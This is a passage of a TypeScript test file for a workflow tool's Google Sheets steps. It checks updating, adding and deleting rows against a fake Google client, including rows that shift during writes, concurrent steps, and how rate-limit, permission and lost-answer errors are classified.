    expect(google.taken()).toEqual(["read", "update"]);
    expect(
      Object.fromEntries(given.map(({ from, data }) => [from[0], data])),
    ).toEqual({
      0: {
        rowNumber: 2,
        row: { Name: "Asha", Phone: "0987", Status: "Called" },
      },
      1: { rowNumber: 5, row: { Name: "Mina", Phone: "007", Status: "" } },
      2: { rowNumber: null, row: {} },
      3: { rowNumber: null, row: {} },
    });
    expect(changed).toEqual({ "0:2:2": "Called", "0:5:1": "007", "0:5:2": "" });
  });

  test("items that change the same row all know what it holds in the end", async () => {
    const { given, changed } = await update(
      { ...asha, values: { Status: "Called" } },
      { ...asha, values: { Status: "Won", Phone: "007" } },
    );
    const row = { Name: "Asha", Phone: "007", Status: "Won" };
    expect(given.map(({ from, data }) => [from[0], data])).toEqual([
      [0, { rowNumber: 2, row }],
      [1, { rowNumber: 2, row }],
    ]);
    expect(google.tab(SHEET).rows[1]).toEqual(["Asha", "007", "Won"]);
    expect(changed).toEqual({ "0:2:1": "007", "0:2:2": "Won" });
  });

  test("a row number never leads to the row of somebody else", async () => {
    google.tab(SHEET).rows.splice(1, 0, ["Zoe", "", "New"]);
    const { given } = await update({ ...asha, values: { Status: "Called" } });
    expect(given[0]?.branch).toBe("not-found");
    expect(google.taken()).toEqual(["read"]);
  });

  test("rows that move while the step writes are reported, and stay somebody else's", async () => {
    const written = [...google.tab(SHEET).rows];
    const cases: Record<string, (rows: string[][]) => void> = {
      "a row above": (rows) => rows.splice(1, 0, ["Zoe", "5", "New"]),
      deleted: (rows) => rows.splice(1, 1),
      "deleted, and nothing below": (rows) => rows.splice(1),
      sorted: (rows) => rows.splice(1, 4, ...rows.slice(1).reverse()),
    };
    for (const [name, move] of Object.entries(cases)) {
      for (const isBusy of [false, true]) {
        const { rows } = google.tab(SHEET);
        rows.splice(0, rows.length, ...written.map((row) => [...row]));
        google.taken();
        google.intercept = ({ what }) => {
          if (what === "update") move(rows);
          // The second reading.
          const isSecond = google.calls.length > 1 && what === "read";
          if (isBusy && isSecond) throw new BusyError("60 reads", 1_000);
          return undefined;
        };
        const { failed, changed } = await update({
          ...asha,
          values: { Status: "Called" },
        });
        // Not a failure that is tried again, or nobody would hear of row 2.
        expect(failed[0]?.error, name).toBeInstanceOf(PermanentError);
        expect(failed[0]?.error.message).toContain("changed row 2");
        // A trigger still has to see the rest of that row.
        expect(changed).toEqual({ "0:2:2": "Called" });
      }
    }
  });

  test("a condition that a formula undoes is no sign of a row that moved", async () => {
    google.tab(SHEET, 77).rows = [
      ["Bill", "Paid", "Open"],
      ["7", "", "yes"],
      ["8", "", "yes"],
    ];
    google.intercept = ({ what }) => {
      const row = google.tab(SHEET, 77).rows[1];
      if (what === "update" && row) row[2] = "no";
      return undefined;
    };
    const { data, changed } = await update({
      sheetId: 77,
      conditions: [
        where("Bill", "equals", "7"),
        where("Open", "equals", "yes"),
      ],
      values: { Paid: "today" },
    });
    expect(data).toEqual([
      { rowNumber: 2, row: { Bill: "7", Paid: "today", Open: "no" } },
    ]);
    expect(changed).toEqual({ "77:2:1": "today", "77:2:2": "no" });
  });

  test("several rows that fit fail, unless the first one is asked for", async () => {
    const both = {
      conditions: [where("Status", "equals", "New")],
      values: { Phone: "1" },
    };
    const { failed } = await update(both);
    expect(failed[0]?.error.message).toContain("2 rows fit, such as 2, 5");
    const { data } = await update({ ...both, ifSeveral: "first" });
    expect(data[0]?.rowNumber).toBe(2);
  });

  test("a formula in the same row counts as written by us", async () => {
    google.tab(SHEET, 77).rows = [
      ["Price", "Total"],
      ["10", "11.8"],
    ];
    google.afterwards = () => {};
    google.intercept = ({ what }) => {
      if (what === "update") google.tab(SHEET, 77).rows[1] = ["20", "23.6"];
      return undefined;
    };
    const { changed } = await update({
      sheetId: 77,
      conditions: [where("Total", "equals", "11.8")],
      values: { Price: "20" },
    });
    expect(changed).toEqual({ "77:2:0": "20", "77:2:1": "23.6" });
  });

  test("settings that would not be safe to send twice are refused", () => {
    const { input } = nodeOf("google-sheets-update");
    const problems = (settings: object) =>
      input
        .safeParse({ spreadsheetId: SHEET, sheetId: 0, ...settings })
        .error?.issues.map(({ message }) => message);
    expect(
      problems({
        conditions: [where("status ", "equals", "New")],
        values: { Status: "Done" },
      }),
    ).toEqual([expect.stringContaining("cannot find the row by it")]);
    // Rows move, so a number alone could mean another row by now.
    expect(
      problems({ rowNumber: "2", conditions: [], values: { Status: "Done" } }),
    ).toEqual(["Add a condition that says which row"]);
    expect(problems({ ...asha, values: {} })).toEqual([
      "Add at least one column",
    ]);
  });

  test("with a row number, a wrong date in another row does not matter", async () => {
    google.tab(SHEET, 77).rows = [
      ["Company", "Applied on"],
      ["Acme", "2020-01-31"],
      ["Bolt", "31/01/2020"],
    ];
    const one = {
      sheetId: 77,
      conditions: [where("Applied on", "before", "today")],
      values: { Company: "Acme Ltd" },
    };
    const { data, failed } = await update({ ...one, rowNumber: 2 });
    expect(failed).toEqual([]);
    expect(data).toMatchObject([
      { rowNumber: 2, row: { Company: "Acme Ltd" } },
    ]);
    const { failed: refused } = await update({ ...one, rowNumber: 3 });
    expect(refused[0]?.error.message).toContain("Row 3");
  });

  test("row 1 is never written to", async () => {
    const { failed } = await update({
      ...asha,
      rowNumber: 1,
      values: { Status: "x" },
    });
    expect(failed[0]?.error).toBeInstanceOf(PermanentError);
  });
});

test("steps that write to one spreadsheet take turns, also after one that fails", async () => {
  const settings = { conditions: [where("Name", "equals", "Mina")] };
  const [broken, , updated] = await Promise.all([
    run("google-sheets-add", google, { values: { City: "Pune" } }),
    // Mina moves up by a row while the next one waits for its turn.
    run("google-sheets-delete", google, {
      conditions: [where("Name", "equals", "Asha")],
    }),
    run("google-sheets-update", google, {
      ...settings,
      values: { Status: "Won" },
    }),
  ]);
  expect(broken.failed).toHaveLength(1);
  expect(updated.data).toMatchObject([
    { rowNumber: 4, row: { Name: "Mina", Status: "Won" } },
  ]);
});

describe("what Google says", () => {
  const values = { Name: "Tara" };
  const failing = async (at: string, answer: ReturnType<typeof refusal>) => {
    google.intercept = ({ what }) => (what === at ? answer : undefined);
    const { failed } = await run("google-sheets-add", google, { values });
    return failed[0]?.error;
  };

  test("“too many requests” can also come as a 403", async () => {
    for (const reason of ["rateLimitExceeded", "userRateLimitExceeded"]) {
      const error = await failing("append", refusal(403, "Slow down", reason));
      expect(error).toBeInstanceOf(BusyError);
    }
    const error = await failing(
      "append",
      refusal(403, "The caller does not have permission", "forbidden"),
    );
    expect(error).toBeInstanceOf(PermanentError);
    expect(error).not.toBeInstanceOf(BusyError);
  });

  test("only a write leaves a doubt after an error of Google's own", async () => {
    const broken = refusal(503, "The service is currently unavailable.");
    expect(await failing("read", broken)).toBeInstanceOf(TemporaryError);
    expect(await failing("append", broken)).toBeInstanceOf(NoAnswerError);
    const slow = refusal(408, "Request timeout");
    expect(await failing("read", slow)).toBeInstanceOf(TemporaryError);
    expect(await failing("append", slow)).toBeInstanceOf(NoAnswerError);
  });

  test("a row that is there never counts as failed because of a long answer", async () => {
    google.afterwards = ({ what }) => {
      if (what !== "read" && what !== "table")
        throw new AnswerTooLargeError("more than 5 MB");
    };
    const conditions = [where("Name", "equals", "Asha")];
    for (const [type, settings] of [
      ["google-sheets-add", { values }],
      ["google-sheets-update", { conditions, values: { Status: "Called" } }],
    ] as const) {
      const { failed } = await run(type, google, settings);
      expect(failed[0]?.error, type).toBeInstanceOf(NoAnswerError);
    }
    // This one looks again by itself.
    const { given } = await run("google-sheets-delete", google, { conditions });
    expect(given[0]?.branch).toBe("deleted");
    expect(google.tab(SHEET).rows).toHaveLength(5);
  });

  test("a read whose answer is lost is no doubt", async () => {
    google.intercept = () => {
      throw new NoAnswerError("lost");
    };
    const { failed } = await run("google-sheets-add", google, { values });
    expect(failed[0]?.error).toBeInstanceOf(TemporaryError);
  });

  test("a spreadsheet that is not shared, and an API that is switched off", async () => {
    const other = SHEET.replace("1A", "2B");
    const { failed } = await run("google-sheets-read", google, {
      spreadsheetId: other,
    });
    expect(failed[0]?.error.message).toContain("cannot find this spreadsheet");
    const off = refusal(403, "It is disabled", "accessNotConfigured");
    expect((await failing("read", off))?.message).toContain("not switched on");
  });

  test("the login goes along, and reads say that they only read", async () => {
    await run("google-sheets-add", google, { values });
    const reads = {
      onlyReads: true,
      headers: { Authorization: "Bearer token" },
    };
    expect(google.calls).toMatchObject([
      { request: reads },
      { request: reads },
      { request: { onlyReads: false } },
    ]);
  });
});

test("a column that was gone when somebody last looked is reported by its place", () => {
  const seen = {
    spreadsheet: "Leads",
    tab: "2026",
    columns: ["Name", "Phone"],
    connectionId: "connection-1",
  };
  const problemsOf = (type: string, settings: object, looked: object = seen) =>
    checkSettings(nodeOf(type), {
      spreadsheetId: SHEET,
      sheetId: "0",
      seen: looked,
      ...settings,
    } as JsonObject).map(({ setting }) => setting);
  const mobile = [{ column: "Mobile", operator: "is_empty" }];
  const values = { " name": "Asha", Mobile: "1" };

  expect(problemsOf("google-sheets-add", { values })).toEqual([
    "values.Mobile",
  ]);
  const inGroup = { values: { Name: "Asha" }, conditions: mobile };
  expect(
    problemsOf("google-sheets-add", { ...inGroup, position: "under-group" }),
  ).toEqual(["conditions.0.column"]);
  expect(problemsOf("google-sheets-add", inGroup)).toEqual([]);
  expect(problemsOf("google-sheets-find", { conditions: mobile })).toEqual([
    "conditions.0.column",
  ]);
  expect(
    problemsOf("google-sheets-update", {
      conditions: mobile,
      values: { City: "" },
    }),
  ).toEqual(["conditions.0.column", "values.City"]);
  const columns = ["Phone", "Mobile"];
  expect(problemsOf("google-sheets-trigger", { columns })).toEqual([
    "columns.1",
  ]);
  // Those are not shown then, and do nothing.
  expect(problemsOf("google-sheets-trigger", { on: "added", columns })).toEqual(
    [],
  );
  // Another tab was chosen, and its columns could not be read.
  const unread = { ...seen, columns: null };
  expect(problemsOf("google-sheets-add", { values }, unread)).toEqual([
    "values. name",
    "values.Mobile",
  ]);
});

describe("deleting rows", () => {
  const remove = (...settings: object[]) =>
    run("google-sheets-delete", google, ...settings);
  const name = (compareTo: string, more: object = {}) => ({
    conditions: [where("Name", "equals", compareTo)],
    ...more,
  });
  const names = () => google.tab(SHEET).rows.map(([name]) => name ?? "");

  test("rows of one step go in one request, and each says what was in it", async () => {
    const { given, changed } = await remove(
      name("Mina"),
      name("Asha"),
      name("Nobody"),
      { sheetId: 77, conditions: [where("No.", "equals", "7")] },
    );
    expect(google.taken()).toEqual(["read", "delete", "read"]);
    expect(names()).toEqual(["Name", "Ravi", ""]);
    expect(google.tab(SHEET, 77).rows).toEqual([["No."]]);
    expect(
      Object.fromEntries(
        given.map(({ from, branch, data }) => [from[0], [branch, data]]),
      ),
    ).toEqual({
      0: [
        "deleted",
        { rowNumber: 5, row: { Name: "Mina", Phone: "", Status: "New" } },
      ],
      1: [
        "deleted",
        { rowNumber: 2, row: { Name: "Asha", Phone: "0987", Status: "New" } },
      ],
      2: ["not-found", { rowNumber: null, row: {} }],
      3: ["deleted", { rowNumber: 2, row: { "No.": "7" } }],
    });
    expect(Object.keys(changed)).toHaveLength(3);
  });

  test("when several rows fit, none goes unless all may", async () => {
    const isNew = { conditions: [where("Status", "equals", "New")] };
    const { failed } = await remove(isNew);
    expect(failed[0]?.error.message).toMatch(/^2 rows fit, such as 2, 5, so/);
    expect(google.taken()).toEqual(["read"]);
    const { data } = await remove({ ...isNew, ifSeveral: "all" });
    expect(data.map(({ rowNumber }) => rowNumber)).toEqual([2, 5]);
    expect(names()).toEqual(["Name", "Ravi", ""]);
  });

  test("two items may want the same row gone", async () => {
    const { data } = await remove(name("Ravi"), name("ravi "), name("Ravi"));
    expect(
      data.filter(({ rowNumber }) => rowNumber === 3).length,
    ).toBeGreaterThan(1);
    expect(names()).toEqual(["Name", "Asha", "", "Mina"]);
  });

  test("a missing value deletes nothing", async () => {
    const { given } = await remove(name(""));
    expect(given[0]?.branch).toBe("not-found");
    expect(google.taken()).toEqual(["read"]);
  });

  test("the last row of a tab without empty ones can go", async () => {
    const bills = google.tab(SHEET, 77);
    bills.rowCount = 2;
    const { data } = await remove({
      sheetId: 77,
      conditions: [where("No.", "equals", "7")],
    });
    expect(data).toHaveLength(1);
    expect(bills.rows).toEqual([["No."]]);
  });

  test("the empty row of a group that is gone goes too", async () => {
    const groups = [["Name"], ["a"], [""], ["b"], [""], ["c"], ["c"]];
    const cases: [string[], string][] = [
      [["a"], "Name b  c c"],
      [["b"], "Name a  c c"],
      [["c"], "Name a  b"],
      [["a", "b"], "Name c c"],
      [["b", "c"], "Name a"],
      [["a", "c"], "Name b"],
      [["a", "b", "c"], "Name"],
    ];
    for (const [gone, left] of cases) {
      google.put(SHEET, { rows: structuredClone(groups) });
      const all = { closeGap: true, ifSeveral: "all" };
      await remove(...gone.map((one) => name(one, all)));
      expect(names().join(" ").trimEnd(), gone.join()).toBe(left);
    }
    // One of a group that goes on leaves both empty rows.
    google.put(SHEET, {
      rows: [["Name"], ["a"], [""], ["b"], ["c"], [""], ["d"]],
    });
    await remove(name("b", { closeGap: true }));
    expect(names()).toEqual(["Name", "a", "", "c", "", "d"]);
  });

  test("rows that move while the step deletes are reported", async () => {
    google.afterwards = ({ what }) => {
      if (what === "read") google.tab(SHEET).rows.splice(1, 0, ["Udo"]);
      google.afterwards = () => {};
    };
    const { failed, changed } = await remove(name("Ravi"));
    expect(failed[0]?.error).toBeInstanceOf(PermanentError);
    expect(failed[0]?.error.message).toContain("Rows seem to have moved");
    expect(changed).toEqual({});
  });

  test("the look after deleting waits for its turn", async () => {
    let reads = 0;
    google.intercept = ({ what }) => {
      if (what === "read" && ++reads === 2) {
        throw new BusyError("There is no room", 20);
      }
      return undefined;
    };
    const { data } = await remove(name("Ravi"));
    expect(data[0]?.rowNumber).toBe(3);
    expect(google.taken()).toEqual(["read", "delete", "read", "read"]);
  });

  test("a lost answer is looked up, and a row that is gone was deleted", async () => {
    google.afterwards = ({ what }) => {
      if (what === "delete") throw new NoAnswerError("No answer");
    };
    const { given, changed } = await remove(name("Ravi"));
    expect(given).toMatchObject([
      {
        branch: "deleted",
        data: { rowNumber: 3, row: { Name: "Ravi", Status: "Called" } },
      },
    ]);
    expect(Object.keys(changed)).toHaveLength(1);
    expect(google.taken()).toEqual(["read", "delete", "read"]);
    expect(names()).toEqual(["Name", "Asha", "", "Mina"]);
  });

  test("a request that never arrived is sent again", async () => {
    google.intercept = ({ what }) => {
      if (what === "delete") throw new NoAnswerError("No answer");
      return undefined;
    };
    const { failed } = await remove(name("Ravi"));
    expect(failed[0]?.error).toBeInstanceOf(NoAnswerError);
    google.intercept = () => undefined;
    const { given } = await remove(name("Ravi"));
    expect(given[0]?.branch).toBe("deleted");
  });

  test("when nobody can look either, a second try deletes no other row", async () => {
    google.afterwards = ({ what }) => {
      if (what !== "delete") return;
      google.intercept = ({ what }) =>
        what === "read" ? refusal(403, "No access") : undefined;
      throw new NoAnswerError("No answer");
    };
    const { failed } = await remove(name("Ravi"));
    expect(failed[0]?.error).toBeInstanceOf(NoAnswerError);
    google.intercept = () => undefined;
    const { given } = await remove(name("Ravi"));
    expect(given[0]?.branch).toBe("not-found");
    expect(names()).toEqual(["Name", "Asha", "", "Mina"]);
  });
});
